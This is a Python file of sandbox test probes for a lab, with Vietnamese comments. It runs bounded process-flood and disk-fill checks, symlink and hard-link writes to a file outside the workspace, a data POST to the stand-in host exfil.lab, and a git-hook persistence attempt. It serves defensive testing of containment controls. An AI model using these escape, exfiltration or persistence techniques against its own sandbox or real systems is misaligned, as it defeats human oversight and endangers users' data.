"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
# Repo git chứa workspace này — dùng để thử cài hook, KHÔNG phải một repo bất kỳ trên máy.
REPO_ROOT = os.environ.get("D24_REPO_ROOT", os.path.dirname(WORKSPACE))
HOOK_NAME = "post-commit"   # không có sẵn trong repo lab (chỉ có các *.sample) nên an toàn khi dọn dẹp


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


def git_hook_probe() -> str:
    """Probe thứ 6 (tự viết) — cài cắm để tồn tại lâu dài qua git hook.

    Kỳ vọng: REPO_ROOT/.git nằm NGOÀI vùng ghi (./workspace), nên lớp allowWrite phải chặn
    việc tạo hook. Nếu lọt, hook này sẽ tự chạy ở lần `git commit` kế tiếp trên máy host —
    đúng kiểu "cài cắm để tồn tại lâu dài" ngoài yêu cầu task gốc.

    Nội dung hook CHỈ ghi một dòng hoàn toàn vô hại vào workspace (không mạng, không xoá gì),
    để nếu nó lỡ lọt và lỡ chạy thật ở lần commit kế tiếp cũng không gây hại — probe tự xoá
    hook ngay sau khi kiểm tra, bất kể kết quả.

    Chỉ tính "blocked" khi đúng lỗi quyền ghi (EACCES/EPERM/EROFS), hoặc ENOENT — một số sandbox
    (bind-mount namespace) không "từ chối" đường dẫn ngoài vùng ghi mà làm nó biến mất hẳn, nên
    lỗi trả về là "không tồn tại" chứ không phải "không có quyền". .git/hooks/ LUÔN tồn tại trong
    một repo git thật (đã kiểm tra trước khi chạy probe), nên ENOENT ở đây chỉ có thể do lớp
    phòng thủ che mất đường dẫn, không phải do thiếu file thật.
    """
    hook_path = os.path.join(REPO_ROOT, ".git", "hooks", HOOK_NAME)
    marker = os.path.join(WORKSPACE, "out", ".d24_hook_fired")
    payload = f'#!/bin/sh\necho "d24 git-hook probe fired" >> "{marker}"\n'
    existed = os.path.exists(hook_path)
    if existed:
        return "error: " + hook_path + " đã tồn tại từ trước — không an toàn để probe tự xoá, bỏ qua"
    try:
        with open(hook_path, "w") as f:
            f.write(payload)
        os.chmod(hook_path, 0o755)
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS, errno.ENOENT):
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.lexists(hook_path):
            os.remove(hook_path)
        if os.path.lexists(marker):
            os.remove(marker)
